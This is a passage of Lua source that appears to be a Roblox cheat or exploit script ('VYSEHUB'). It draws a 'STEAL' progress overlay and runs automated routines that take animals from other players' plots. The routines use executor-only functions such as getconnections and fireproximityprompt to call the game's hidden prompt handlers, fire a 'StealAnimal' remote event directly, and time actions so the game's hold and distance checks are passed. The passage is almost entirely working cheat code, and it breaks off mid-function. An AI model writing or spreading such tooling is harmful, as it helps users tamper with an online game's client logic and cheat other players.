		photo1Background.Size = UDim2.new(1, 0, 1, 0)
		photo1Background.BackgroundTransparency = 1
		photo1Background.Image = "rbxassetid://90631990302263"
		photo1Background.ImageColor3 = Color3.fromRGB(255, 255, 255)
		photo1Background.ImageTransparency = 0.22
		photo1Background.ScaleType = Enum.ScaleType.Crop
		photo1Background.ZIndex = 0
		photo1Background.Parent = bar
		Instance.new("UICorner", photo1Background).CornerRadius = UDim.new(0, 22)
		local barGradient = Instance.new("UIGradient", bar)
		barGradient.Color = ColorSequence.new(Color3.fromRGB(36, 36, 42), Color3.fromRGB(8, 8, 11))
		barGradient.Rotation = 0
		local barStroke = Instance.new("UIStroke", bar)
		barStroke.Color = Color3.fromRGB(245, 245, 248)
		barStroke.Thickness = 1.4
		barStroke.Transparency = 0.22
		local brand = Instance.new("TextLabel")
		brand.BackgroundTransparency = 1
		brand.Position = UDim2.fromOffset(14, 7)
		brand.Size = UDim2.fromOffset(100, 18)
		brand.Font = Enum.Font.FredokaOne
		brand.TextSize = 14
		brand.TextColor3 = Color3.fromRGB(255, 255, 255)
		brand.TextXAlignment = Enum.TextXAlignment.Left
		brand.Text = "STEAL"
		brand.Parent = bar
		local disc = Instance.new("TextLabel")
		disc.BackgroundTransparency = 1
		disc.Position = UDim2.fromOffset(0, 0)
		disc.Size = UDim2.fromOffset(1, 1)
		disc.Font = Enum.Font.FredokaOne
		disc.TextSize = 9
		disc.TextColor3 = Color3.fromRGB(170, 172, 180)
		disc.TextXAlignment = Enum.TextXAlignment.Left
		disc.Text = ""
		disc.Visible = false
		disc.Parent = bar
		local execL = Instance.new("TextLabel")
		execL.BackgroundTransparency = 1
		execL.AnchorPoint = Vector2.new(1, 0)
		execL.Position = UDim2.new(1, -14, 0, 8)
		execL.Size = UDim2.fromOffset(120, 14)
		execL.Font = Enum.Font.FredokaOne
		execL.TextSize = 10
		execL.TextColor3 = Color3.fromRGB(220, 220, 230)
		execL.TextXAlignment = Enum.TextXAlignment.Right
		execL.TextTruncate = Enum.TextTruncate.AtEnd
		execL.Text = execName
			execL.Visible = false
		execL.Parent = bar
		local pct = Instance.new("TextLabel")
		pct.BackgroundTransparency = 1
		pct.AnchorPoint = Vector2.new(0, 0)
		pct.Position = UDim2.fromOffset(14, 30)
		pct.Size = UDim2.fromOffset(78, 30)
		pct.Font = Enum.Font.FredokaOne
		pct.TextSize = 26
		pct.TextColor3 = Color3.fromRGB(255, 255, 255)
		pct.TextXAlignment = Enum.TextXAlignment.Left
		pct.Text = "0%"
		pct.Parent = bar
		local track = Instance.new("Frame")
		track.Name = "Track"
		track.Position = UDim2.fromOffset(122, 8)
		track.Size = UDim2.new(1, -144, 0, 27)
		track.BackgroundColor3 = Color3.fromRGB(8, 8, 10)
		track.BorderSizePixel = 0
		track.Parent = bar
		Instance.new("UICorner", track).CornerRadius = UDim.new(1, 0)
		local fill = Instance.new("Frame")
		fill.Name = "Fill"
		fill.Size = UDim2.new(0, 0, 1, 0)
		fill.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		fill.BorderSizePixel = 0
		fill.Parent = track
		Instance.new("UICorner", fill).CornerRadius = UDim.new(1, 0)
		local pingL = Instance.new("TextLabel")
		pingL.BackgroundTransparency = 1
		pingL.Position = UDim2.fromOffset(0, 0)
		pingL.Size = UDim2.fromOffset(1, 1)
		pingL.Font = Enum.Font.FredokaOne
		pingL.TextSize = 10
		pingL.TextColor3 = Color3.fromRGB(190, 192, 200)
		pingL.TextXAlignment = Enum.TextXAlignment.Left
		pingL.Text = "PING 0ms"
		pingL.Visible = false
		pingL.Parent = bar
		local radiusL = Instance.new("TextLabel")
		radiusL.BackgroundTransparency = 1
		radiusL.Position = UDim2.fromOffset(122, 48)
		radiusL.Size = UDim2.fromOffset(260, 16)
		radiusL.Font = Enum.Font.FredokaOne
		radiusL.TextSize = 10
		radiusL.TextColor3 = Color3.fromRGB(190, 192, 200)
		radiusL.TextXAlignment = Enum.TextXAlignment.Left
		radiusL.Text = "FPS 0 · 0ms"
		radiusL.Parent = bar
		local fpsL = Instance.new("TextLabel")
		fpsL.BackgroundTransparency = 1
		fpsL.AnchorPoint = Vector2.new(1, 0)
		fpsL.Position = UDim2.fromOffset(0, 0)
		fpsL.Size = UDim2.fromOffset(1, 1)
		fpsL.Font = Enum.Font.FredokaOne
		fpsL.TextSize = 10
		fpsL.TextColor3 = Color3.fromRGB(190, 192, 200)
		fpsL.TextXAlignment = Enum.TextXAlignment.Right
		fpsL.Text = ""
		fpsL.Visible = false
		fpsL.Parent = bar
		do
			local UIS = game:GetService("UserInputService")
			local dragging, dragStart, startPos = false, nil, nil
			bar.InputBegan:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
					dragging = true
					dragStart = input.Position
					startPos = bar.Position
				end
			end)
			UIS.InputChanged:Connect(function(input)
				if not dragging then return end
				if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
					local d = input.Position - dragStart
					bar.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
				end
			end)
			UIS.InputEnded:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
					dragging = false
				end
			end)
		end
		local frames, acc = 0, 0
		local stealBarConn
		stealBarConn = RunService.RenderStepped:Connect(function(dt)
			if not stealGui.Parent then
				pcall(function() stealBarConn:Disconnect() end)
				return
			end
			bar.Visible = true
			frames = frames + 1
			acc = acc + dt
			local p = tonumber(v1Progress) or 0
			pcall(function()
				if V2 and V2.busy and tonumber(V2.progress) then p = math.max(p, tonumber(V2.progress)) end
			end)
			pcall(function()
				if V3New and V3New.busy and tonumber(V3New.progress) then p = math.max(p, tonumber(V3New.progress)) end
			end)
			p = math.clamp(p, 0, 1)
			fill.Size = UDim2.new(p, 0, 1, 0)
			local label = StealState.label
			if type(label) == "string" and label ~= "" and string.find(label, "%%") then
				pct.Text = label
			else
				pct.Text = tostring(math.floor(p * 100 + 0.5)) .. "%"
			end
			if acc >= 0.25 then
				local fps = math.floor(frames / acc + 0.5)
				frames, acc = 0, 0
				local ping = 0
				pcall(function()
					ping = math.floor((Player:GetNetworkPing() or 0) * 1000 + 0.5)
				end)
				local radius = tonumber(_G.__ExoticAutoStealDelayRadius)
					or tonumber(autoStealValues and autoStealValues.Radius)
					or 60
				pingL.Text = "PING " .. tostring(ping) .. "ms"
				radiusL.Text = "FPS " .. tostring(fps) .. " · " .. tostring(ping) .. "ms"
				fpsL.Text = "FPS " .. tostring(fps)
				execL.Text = execName
			end
		end)
		local function applyStealBarStyle()
			if not bar or not bar.Parent then return false end
			bar.AnchorPoint = Vector2.new(0.5, 1)
			bar.Size = UDim2.new(0, 460, 0, 72)
			bar.Position = UDim2.new(0.5, 0, 1, -22)
			bar.BackgroundColor3 = Color3.fromRGB(18, 20, 24)
			bar.BackgroundTransparency = 0.05
			barGradient.Color = ColorSequence.new(Color3.fromRGB(36, 36, 42), Color3.fromRGB(8, 8, 11))
			barGradient.Rotation = 0
			barStroke.Color = Color3.fromRGB(245, 245, 248)
			barStroke.Thickness = 1.4
			barStroke.Transparency = 0.22
			brand.Position = UDim2.fromOffset(14, 7); brand.Size = UDim2.fromOffset(100, 18); brand.Text = "STEAL"; brand.TextSize = 14
			pct.AnchorPoint = Vector2.new(0, 0); pct.Position = UDim2.fromOffset(14, 30); pct.Size = UDim2.fromOffset(78, 30); pct.TextSize = 26; pct.TextXAlignment = Enum.TextXAlignment.Left
			track.Position = UDim2.fromOffset(122, 8); track.Size = UDim2.new(1, -144, 0, 27); track.BackgroundColor3 = Color3.fromRGB(8, 8, 10)
			fill.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			radiusL.Position = UDim2.fromOffset(122, 48); radiusL.Size = UDim2.fromOffset(260, 16); radiusL.TextSize = 10; radiusL.TextXAlignment = Enum.TextXAlignment.Left
			disc.Visible = false; pingL.Visible = false; fpsL.Visible = false; execL.Visible = false
			return true
		end
		_G.__VYSEHUBResetStealBar = function()
			if not bar or not bar.Parent then return false end
			applyStealBarStyle()
			bar.Size = UDim2.new(0, 460, 0, 72)
			bar.Position = UDim2.new(0.5, 0, 1, -22)
			bar.BackgroundColor3 = Color3.fromRGB(18, 20, 24)
			bar.BackgroundTransparency = 0.05
			barStroke.Color = Color3.fromRGB(245, 245, 248)
			barStroke.Thickness = 1.4
			barStroke.Transparency = 0.22
			barGradient.Color = ColorSequence.new(Color3.fromRGB(36, 36, 42), Color3.fromRGB(8, 8, 11))
			barGradient.Rotation = 0
			brand.Position = UDim2.fromOffset(14, 7); brand.Size = UDim2.fromOffset(100, 18); brand.Text = "STEAL"
			pct.AnchorPoint = Vector2.new(0, 0); pct.Position = UDim2.fromOffset(14, 30); pct.Size = UDim2.fromOffset(78, 30); pct.TextSize = 26; pct.TextXAlignment = Enum.TextXAlignment.Left
			track.Position = UDim2.fromOffset(122, 8); track.Size = UDim2.new(1, -144, 0, 27); track.BackgroundColor3 = Color3.fromRGB(8, 8, 10)
			radiusL.Position = UDim2.fromOffset(122, 48); radiusL.Size = UDim2.fromOffset(260, 16); radiusL.TextXAlignment = Enum.TextXAlignment.Left
			disc.Visible = false; pingL.Visible = false; fpsL.Visible = false; execL.Visible = false
			return true
		end
		if type(_G.__ExoticTrackConn) == "function" then pcall(_G.__ExoticTrackConn, stealBarConn) end
		if type(_G.__ExoticTrackStopper) == "function" then
			_G.__ExoticTrackStopper(function()
				pcall(function() stealBarConn:Disconnect() end)
				pcall(function() stealGui:Destroy() end)
			end)
		end
	end
	local function initializeAutoStealSync()
	if syncRemotes then return true end
	local ok = pcall(function()
	local Packages = ReplicatedStorage:WaitForChild("Packages", 10)
	local Datas = ReplicatedStorage:WaitForChild("Datas", 10)
	if not Packages or not Datas then return end
	AnimalsData = require(Datas:WaitForChild("Animals"))
	local folder = Packages:WaitForChild("Synchronizer")
	syncRemotes = {
	channelFolder = folder:WaitForChild("Channel"),
	routeRemote = folder:WaitForChild("CommunicationRoute"),
	requestData = folder:FindFirstChild("RequestData"),
	}
	end)
	return ok and syncRemotes ~= nil
	end
	local function splitSyncPath(path)
	if typeof(path) == "table" then return path end
	local out = {}
	for part in string.gmatch(tostring(path), "[^%.]+") do
	table.insert(out, tonumber(part) or part)
	end
	return out
	end
	local function resolveSyncPath(path, root)
	local current = root
	local parent = nil
	local key = nil
	for _, part in ipairs(splitSyncPath(path)) do
	parent = current
	key = part
	current = current and current[part] or nil
	end
	return current, parent, key
	end
	local function applyPlotSyncDiff(channelName, packet)
	local cache = plotAnimalSync.caches[channelName]
	if typeof(cache) ~= "table" then return end
	local path, action, a, b = packet[1], packet[2], packet[3], packet[4]
	local current, parent, key = resolveSyncPath(path, cache)
	if action == "Changed" then
	if parent ~= nil then parent[key] = a end
	elseif action == "ArrayInsert" then
	if current ~= nil then table.insert(current, b, a) end
	elseif action == "ArrayRemoved" then
	if current ~= nil then table.remove(current, b) end
	elseif action == "DictionaryInsert" then
	if current ~= nil then current[b] = a end
	elseif action == "DictionaryRemoved" then
	if current ~= nil then current[b] = nil end
	end
	end
	local function attachPlotChannel(remote)
	if not syncRemotes or plotAnimalSync.connections[remote] then return end
	local channelName = tostring(remote.Name)
	if not plots:FindFirstChild(channelName) then return end
	if syncRemotes.requestData and plotAnimalSync.caches[channelName] == nil then
	local ok, data = pcall(function() return syncRemotes.requestData:InvokeServer(channelName) end)
	plotAnimalSync.caches[channelName] = (ok and typeof(data) == "table") and data or {}
	elseif plotAnimalSync.caches[channelName] == nil then
	plotAnimalSync.caches[channelName] = {}
	end
	plotAnimalSync.connections[remote] = remote.OnClientEvent:Connect(function(queue)
	for _, packet in ipairs(queue) do applyPlotSyncDiff(channelName, packet) end
	end)
	end
	local function detachPlotChannel(channelName)
	for remote, conn in pairs(plotAnimalSync.connections) do
	if tostring(remote.Name) == tostring(channelName) then
	conn:Disconnect()
	plotAnimalSync.connections[remote] = nil
	plotAnimalSync.caches[tostring(channelName)] = nil
	break
	end
	end
	end
	local function startAutoStealSync()
	if syncStarted then return true end
	if not initializeAutoStealSync() then return false end
	if not syncRemotes or not syncRemotes.channelFolder then return false end
	for _, child in ipairs(syncRemotes.channelFolder:GetChildren()) do
	if child:IsA("RemoteEvent") then attachPlotChannel(child) end
	end
	syncRemotes.channelFolder.ChildAdded:Connect(function(child)
	if child:IsA("RemoteEvent") then attachPlotChannel(child) end
	end)
	syncRemotes.routeRemote.OnClientEvent:Connect(function(actions)
	for _, action in ipairs(actions) do
	local kind, channelName = action[1], tostring(action[2])
	if plots:FindFirstChild(channelName) then
	if kind == "ListenerAdded" then
	local remote = syncRemotes.channelFolder:FindFirstChild(channelName)
	if remote and remote:IsA("RemoteEvent") then attachPlotChannel(remote) end
	elseif kind == "ListenerRemoved" then
	detachPlotChannel(channelName)
	end
	end
	end
	end)
	syncStarted = true
	return true
	end
	local function getPlotChannelData(plotName)
	return plotAnimalSync.caches[plotName]
	end
	local function getAnimalPosition(animalData)
	local plot = plots:FindFirstChild(animalData.plot)
	local podiums = plot and plot:FindFirstChild("AnimalPodiums")
	local podium = podiums and podiums:FindFirstChild(animalData.slot)
	return podium and podium:GetPivot().Position
	end
	local function distToAnimal(animalData)
	local character = Player.Character
	local hrp = character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("UpperTorso"))
	if not hrp then return math.huge end
	local pos = getAnimalPosition(animalData)
	if not pos then return math.huge end
	return (hrp.Position - pos).Magnitude
	end
	local function scanAllPlots()
	if not plots then return {} end
	local newCache = {}
	for _, plot in ipairs(plots:GetChildren()) do
	local cache = getPlotChannelData(plot.Name)
	local animalList = cache and cache.AnimalList
	if typeof(animalList) == "table" then
	for slot, animalData in pairs(animalList) do
	if type(animalData) == "table" then
	local animalName = animalData.Index
	local animalInfo = AnimalsData[animalName]
	if animalInfo then
	table.insert(newCache, {
	name = animalInfo.DisplayName or animalName,
	plot = plot.Name,
	slot = tostring(slot),
	uid = plot.Name .. "_" .. tostring(slot),
	})
	end
	end
	end
	end
	end
	allAnimalsCache = newCache
	return #allAnimalsCache
	end
	local function buildStealCallbacks(prompt)
	if InternalStealCache[prompt] then return end
	local data = { holdCallbacks = {}, triggerCallbacks = {}, ready = true }
	local ok1, conns1 = false, nil
	if getconnections then ok1, conns1 = pcall(getconnections, prompt.PromptButtonHoldBegan) end
	if ok1 and type(conns1) == "table" then
	for _, conn in ipairs(conns1) do
	if type(conn.Function) == "function" then table.insert(data.holdCallbacks, conn.Function) end
	end
	end
	local ok2, conns2 = false, nil
	if getconnections then ok2, conns2 = pcall(getconnections, prompt.Triggered) end
	if ok2 and type(conns2) == "table" then
	for _, conn in ipairs(conns2) do
	if type(conn.Function) == "function" then table.insert(data.triggerCallbacks, conn.Function) end
	end
	end
	if #data.holdCallbacks > 0 or #data.triggerCallbacks > 0 then
	InternalStealCache[prompt] = data
	end
	end
	local function executeStealAsync(prompt, animalData)
	local data = InternalStealCache[prompt]
	if not data or not data.ready then return false end
	data.ready = false
	local label = animalData and animalData.name or "Animal"
	StealState.active = true
	StealState.startTime = tick()
	StealState.phase = "holding"
	StealState.label = label
	setStealState(false)
	v1Progress = 0
	local runGeneration = autoStealGeneration
	task.spawn(function()
	CONFIG_AUTO_STEAL.HOLD_MIN = autoStealValues.Duration or CONFIG_AUTO_STEAL.HOLD_MIN
	CONFIG_AUTO_STEAL.HOLD_MAX = CONFIG_AUTO_STEAL.HOLD_MIN + 1.3
	for _, fn in ipairs(data.holdCallbacks) do task.spawn(fn) end
	while tick() - StealState.startTime < CONFIG_AUTO_STEAL.HOLD_MIN do
	if runGeneration ~= autoStealGeneration then data.ready = true; return end
	if not CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED or not prompt.Parent then break end
	local elapsed = tick() - StealState.startTime
	v1Progress = math.clamp(elapsed / CONFIG_AUTO_STEAL.HOLD_MAX, 0, 1)
	task.wait(0.05)
	end
	StealState.phase = "waitingRange"
	local alreadyInRange = animalData and distToAnimal(animalData) <= CONFIG_AUTO_STEAL.STEAL_RANGE
	local fired = false
	while runGeneration == autoStealGeneration and CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED and prompt.Parent do
	local elapsed = tick() - StealState.startTime
	v1Progress = math.clamp(elapsed / CONFIG_AUTO_STEAL.HOLD_MAX, 0, 1)
	if elapsed > CONFIG_AUTO_STEAL.HOLD_MAX then break end
	if animalData and distToAnimal(animalData) <= CONFIG_AUTO_STEAL.STEAL_RANGE then
	if not alreadyInRange then task.wait(CONFIG_AUTO_STEAL.ENTRY_DELAY) end
	for _, fn in ipairs(data.triggerCallbacks) do task.spawn(fn) end
	fired = true
	break
	end
	task.wait(0.05)
	end
	if runGeneration ~= autoStealGeneration then data.ready = true; return end
	if fired then
	StealState.totalSteals = StealState.totalSteals + 1
	StealState.lastResult = "Stole " .. label
	StealState.phase = "success"
	setStealState(true)
	else
	StealState.failedSteals = StealState.failedSteals + 1
	StealState.lastResult = "Missed window: " .. label
	StealState.phase = "failed"
	end
	StealState.active = false
	StealState.lastResultTime = tick()
	v1Progress = 1
	task.wait(CONFIG_AUTO_STEAL.COOLDOWN)
	v1Progress = 0
	data.ready = true
	end)
	return true
	end
	local function attemptSteal(prompt, animalData)
	if not prompt or not prompt.Parent then return false end
	buildStealCallbacks(prompt)
	return executeStealAsync(prompt, animalData)
	end
                local V3New = {
                    busy = false,
                    active = false,
                    progress = 0,
                    isStealing = false,
                    currentTarget = nil,
                    totalSteals = 0,
                    failedSteals = 0,
                    lastResult = "",
                    generation = 0,
                    phase = "idle",
                    startTime = 0,
                    data = {}
                }
                local V3Config = {
                    RADIUS = 65,
					HOLD_MIN = 1.3,
					HOLD_MAX = 2.6,
					NEAR_TARGET_RANGE = 20,
					ENTRY_DELAY = 0.3,
					FIRE_RANGE = 12,
                    COOLDOWN = 0.45,
                }
					local v3TargetCache = { prompt = nil, radius = 0, expiresAt = 0 }
                local function v3NewFindNearestPrompt(searchRadius)
					local radius = math.max(0, tonumber(searchRadius) or V3Config.RADIUS)
					if v3TargetCache.expiresAt > tick()
					and v3TargetCache.radius == radius
					and v3TargetCache.prompt
					and v3TargetCache.prompt.Parent then
					return v3TargetCache.prompt
					end
                    local char = Player.Character
                    local root = char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso"))
                    if not root then return nil end
					local nearest, nearestDistSq = nil, math.huge
					local radiusSq = radius * radius
                    for _, plot in ipairs(plots:GetChildren()) do
                        local sign = plot:FindFirstChild("PlotSign")
                        local yourBase = sign and sign:FindFirstChild("YourBase")
                        if plot:IsA("Model") and not (yourBase and yourBase:IsA("BillboardGui") and yourBase.Enabled) then
                            local pods = plot:FindFirstChild("AnimalPodiums")
                            if pods then
                                for _, pod in ipairs(pods:GetChildren()) do
                                    local spawn = pod:FindFirstChild("Base") and pod.Base:FindFirstChild("Spawn")
                                    if spawn then
									local delta = spawn.Position - root.Position
									local distanceSq = delta:Dot(delta)
									if distanceSq <= radiusSq and distanceSq < nearestDistSq then
										local prompt = getCachedStealPrompt(spawn)
										if prompt then nearest, nearestDistSq = prompt, distanceSq end
                                        end
                                    end
                                end
                            end
                        end
                    end
					v3TargetCache.prompt = nearest
					v3TargetCache.radius = radius
					v3TargetCache.expiresAt = tick() + 0.12
                    return nearest
                end
                _G.__ExoticAutoGrabTargetInRadius = function(radius)
                    return v3NewFindNearestPrompt(radius or 65) ~= nil
                end
                local function v3NewGetPromptDistance(prompt)
                    local char = Player.Character
                    local root = char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso"))
                    if not root then return math.huge end
                    local part = prompt.Parent
                    if part and part:IsA("Attachment") then part = part.Parent end
                    if part and part:IsA("BasePart") then
                        return (part.Position - root.Position).Magnitude
                    end
                    local ok, pos = pcall(function() return prompt.Parent and prompt.Parent.WorldPosition end)
                    if ok and pos then
                        return (pos - root.Position).Magnitude
                    end
                    return math.huge
                end
				local function v3NewGetPromptCallbacks(prompt)
                    local data = V3New.data[prompt]
                    if data then return data end
                    data = { hold = {}, trigger = {}, ready = true }
                    if getconnections then
                        for _, conn in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
                            if conn.Function then
                                table.insert(data.hold, conn.Function)
                            end
                        end
                        for _, conn in ipairs(getconnections(prompt.Triggered)) do
                            if conn.Function then
                                table.insert(data.trigger, conn.Function)
                            end
                        end
                    end
                    V3New.data[prompt] = data
					return data
				end
				local function v3NewTriggerPrompt(prompt, data)
					if not prompt or not prompt.Parent then return false end
					if Player:GetAttribute("Stealing") == true then return false end
					local invoked = false
					for _, callback in ipairs(data.trigger) do
						local ok = pcall(callback)
						if ok then invoked = true end
					end
					if not invoked and Player:GetAttribute("Stealing") ~= true and typeof(fireproximityprompt) == "function" then
						local ok = pcall(fireproximityprompt, prompt)
						invoked = ok or invoked
					end
					if not invoked and Player:GetAttribute("Stealing") ~= true then
						local ok = pcall(function()
							prompt:InputHoldBegin()
							task.wait(0.05)
							prompt:InputHoldEnd()
						end)
						invoked = ok
					end
					return invoked
				end
				local function v3NewExecuteSteal(prompt)
					if V3New.busy or not prompt or not prompt.Parent then return end
					if Player:GetAttribute("Stealing") == true then return end
					local data = v3NewGetPromptCallbacks(prompt)
					if #data.trigger == 0 then
						V3New.data[prompt] = nil
						data = v3NewGetPromptCallbacks(prompt)
					end
                    if not data.ready then return end
                    data.ready = false
                    V3New.busy = true
                    V3New.active = true
                    V3New.isStealing = true
                    V3New.startTime = tick()
                    V3New.progress = 0
                    V3New.phase = "holding"
                    V3New.generation = V3New.generation + 1
                    local runGen = V3New.generation
                    setStealState(true)
                    task.spawn(function()
                        for _, callback in ipairs(data.hold) do
                            task.spawn(callback)
                        end
                        local holdStart = tick()
                        while V3New.busy and tick() - holdStart < V3Config.HOLD_MIN do
                            if runGen ~= V3New.generation then return end
                            V3New.progress = math.clamp((tick() - holdStart) / V3Config.HOLD_MIN, 0, 1)
                            v1Progress = V3New.progress
							task.wait(0.05)
                        end
                        if runGen ~= V3New.generation then return end
                        V3New.progress = 1
                        v1Progress = 1
                        V3New.phase = "waiting"
						local wasInRange = v3NewGetPromptDistance(prompt) <= V3Config.FIRE_RANGE
                        local fired = false
						while runGen == V3New.generation and
							prompt.Parent and
							CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED and Player:GetAttribute("Stealing") ~= true do
                            V3New.progress = 1
                            v1Progress = 1
							local promptDistance = v3NewGetPromptDistance(prompt)
							if promptDistance > V3Config.NEAR_TARGET_RANGE and tick() - holdStart > V3Config.HOLD_MAX then
								break
							end
							if promptDistance <= V3Config.FIRE_RANGE then
								if not wasInRange then
									task.wait(V3Config.ENTRY_DELAY)
									if runGen ~= V3New.generation or not prompt.Parent
									or v3NewGetPromptDistance(prompt) > V3Config.FIRE_RANGE then
										task.wait(0.05)
										continue
									end
								end
                                V3New.phase = "triggering"
								local didTrigger = v3NewTriggerPrompt(prompt, data)
								if not didTrigger then
									V3New.phase = "waiting"
									task.wait(0.05)
									continue
								end
                                V3New.totalSteals = V3New.totalSteals + 1
                                StealState.totalSteals = StealState.totalSteals + 1
                                V3New.lastResult = "✅ ROBADO!"
                                StealState.lastResult = "Stole"
                                fired = true
                                V3New.isStealing = true
                                V3New.phase = "success"
                                break
                            end
							task.wait(0.05)
                        end
                        if runGen ~= V3New.generation then return end
                        V3New.active = false
                        V3New.isStealing = false
                        V3New.busy = false
                        data.ready = true
                        setStealState(false)
                        if not fired then
                            V3New.failedSteals = V3New.failedSteals + 1
	                            V3New.lastResult = "❌ FAILED"
                            V3New.phase = "failed"
                        end
                        V3New.lastResultTime = tick()
                        StealState.lastResultTime = tick()
                        task.wait(V3Config.COOLDOWN)
                        if runGen ~= V3New.generation then return end
                        V3New.progress = 0
                        v1Progress = 0
                        V3New.phase = "idle"
                    end)
                end
	local lbStealData = {}
	local lbIsStealing = false
	local lbStealStartedAt = 0
	local function lbIsMyPlotByName(plotName)
		local plotsRoot = workspace:FindFirstChild("Plots")
		if not plotsRoot then return false end
		local plot = plotsRoot:FindFirstChild(plotName)
		if not plot then return false end
		local sign = plot:FindFirstChild("PlotSign")
		if sign then
			local yb = sign:FindFirstChild("YourBase")
			if yb and yb:IsA("BillboardGui") then
				return yb.Enabled == true
			end
		end
		return false
	end
	local function lbFindNearestPrompt(radius)
		local char = Player.Character
		if not char then return nil, nil end
		local root = char:FindFirstChild("HumanoidRootPart")
		if not root then return nil, nil end
		local plotsRoot = workspace:FindFirstChild("Plots")
		if not plotsRoot then return nil, nil end
		radius = tonumber(radius) or tonumber(autoStealValues.Radius) or 60
		local nearestPrompt, nearestDist, nearestName = nil, math.huge, nil
		local rpos = root.Position
		for _, plot in ipairs(plotsRoot:GetChildren()) do
			if not lbIsMyPlotByName(plot.Name) then
				local pods = plot:FindFirstChild("AnimalPodiums")
				if pods then
					for _, pod in ipairs(pods:GetChildren()) do
						pcall(function()
							local base = pod:FindFirstChild("Base")
							local spawn = base and base:FindFirstChild("Spawn")
							if spawn then
								local sp = spawn.Position
								local dx, dy, dz = sp.X - rpos.X, sp.Y - rpos.Y, sp.Z - rpos.Z
								local dist = math.sqrt(dx*dx + dy*dy + dz*dz)
								if dist < nearestDist and dist <= radius then
									local att = spawn:FindFirstChild("PromptAttachment")
									if att then
										for _, child in ipairs(att:GetChildren()) do
											if child:IsA("ProximityPrompt") and child.ActionText and child.ActionText:find("Steal") then
												nearestPrompt = child
												nearestDist = dist
												nearestName = pod.Name
												break
											end
										end
									end
								end
							end
						end)
					end
				end
			end
		end
		return nearestPrompt, nearestName
	end
	local V1DonorConfig = {
		HOLD_TIME = 1.33,
		POST_HOLD = 1.15,
		MAX_TOTAL_TIME = 2.99,
		AVERAGE_TRIGGER_DISTANCE = 6.8,
		TRYHARD_TRIGGER_DISTANCE = 7.1,
		EXTRA_DELAY = 0,
		COOLDOWN = 0.05,
	}
	local function getV1DonorTriggerDistance()
		return (_G.__ExoticAutoStealDelayPreference == "Tryhard")
			and V1DonorConfig.TRYHARD_TRIGGER_DISTANCE
			or V1DonorConfig.AVERAGE_TRIGGER_DISTANCE
	end
	local function v1DonorExecuteSteal(prompt, podName)
		if lbIsStealing or not prompt or not prompt.Parent then return false end
		if Player:GetAttribute("Stealing") == true then return false end
		for old in pairs(lbStealData) do
			if not old.Parent then lbStealData[old] = nil end
		end
		local data = lbStealData[prompt]
		if not data then
			data = { hold = {}, trigger = {}, ready = true }
			lbStealData[prompt] = data
			pcall(function()
				if type(getconnections) ~= "function" then return end
				for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
					if c.Function then table.insert(data.hold, c.Function) end
				end
				for _, c in ipairs(getconnections(prompt.Triggered)) do
					if c.Function then table.insert(data.trigger, c.Function) end
				end
			end)
		end
		if not data.ready then return false end
		local generation = autoStealGeneration
		data.ready = false
		lbIsStealing = true
		lbStealStartedAt = tick()
		V3New.busy = true
		V3New.active = true
		V3New.isStealing = true
		V3New.currentTarget = prompt
		V3New.startTime = lbStealStartedAt
		V3New.progress = 0
		V3New.phase = "holding"
		StealState.active = true
		StealState.startTime = lbStealStartedAt
		StealState.phase = "holding"
		v1Progress = 0
		setStealState(true)
		local stealRadius = tonumber(autoStealValues.Radius) or 60
		local duration = tonumber(autoStealValues.Duration) or 1.33
		local stopPct = math.clamp((tonumber(autoStealValues.StopPercent) or 75) / 100, 0.5, 1)
		local stopTime = duration * stopPct
		local delayRadius = tonumber(autoStealValues.DelayRadius) or 9
		local function active()
			return generation == autoStealGeneration and lbIsStealing and CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED
		end
		local function distance()
			if not prompt.Parent or not prompt.Parent.Parent then return nil end
			local char = Player.Character
			local root = char and char:FindFirstChild("HumanoidRootPart")
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if not root or not hum or hum.Health <= 0 then return nil end
			local parent = prompt.Parent
			local part = parent:IsA("BasePart") and parent or parent.Parent
			if not part or not part:IsA("BasePart") then return nil end
			return (root.Position - part.Position).Magnitude
		end
		local function valid()
			if not active() then return false end
			local d = distance()
			return d ~= nil and d <= stealRadius
		end
		task.spawn(function()
			local success, err = pcall(function()
				for _, fn in ipairs(data.hold) do task.spawn(fn) end
				local started = tick()
				while valid() and tick() - started < stopTime do
					local p = math.clamp((tick() - started) / duration, 0, 1)
					V3New.progress = p
					v1Progress = p
					StealState.label = math.floor(p * 100) .. "%"
					task.wait()
				end
				if not valid() then return end
				local stopProgress = math.clamp(stopTime / duration, 0, 1)
				V3New.phase = "approach"
				StealState.phase = "approach"
				local deadline = tick() + math.max(2.99 - stopTime - math.max(duration - stopTime, 0), 0.05)
				while valid() do
					local d = distance()
					if d and d <= delayRadius then break end
					if tick() >= deadline then return end
					task.wait()
				end
				if not valid() then return end
				local fillStart = tick()
				local fillDuration = math.max(duration - stopTime, 0.05)
				V3New.phase = "stealing"
				StealState.phase = "stealing"
				while valid() do
					local fp = math.clamp((tick() - fillStart) / fillDuration, 0, 1)
					local p = stopProgress + fp * (1 - stopProgress)
					V3New.progress = p
					v1Progress = p
					StealState.label = math.floor(p * 100) .. "%"
					if fp >= 1 then break end
					task.wait()
				end
				if not valid() then return end
				V3New.phase = "triggering"
				StealState.phase = "triggering"
				for _, fn in ipairs(data.trigger) do task.spawn(fn) end
				local remote = ReplicatedStorage:FindFirstChild("StealAnimal")
				if remote and remote:IsA("RemoteEvent") and podName then
					pcall(function() remote:FireServer(podName) end)
				end
				if #data.trigger == 0 then
					if type(fireproximityprompt) == "function" then
						pcall(fireproximityprompt, prompt)
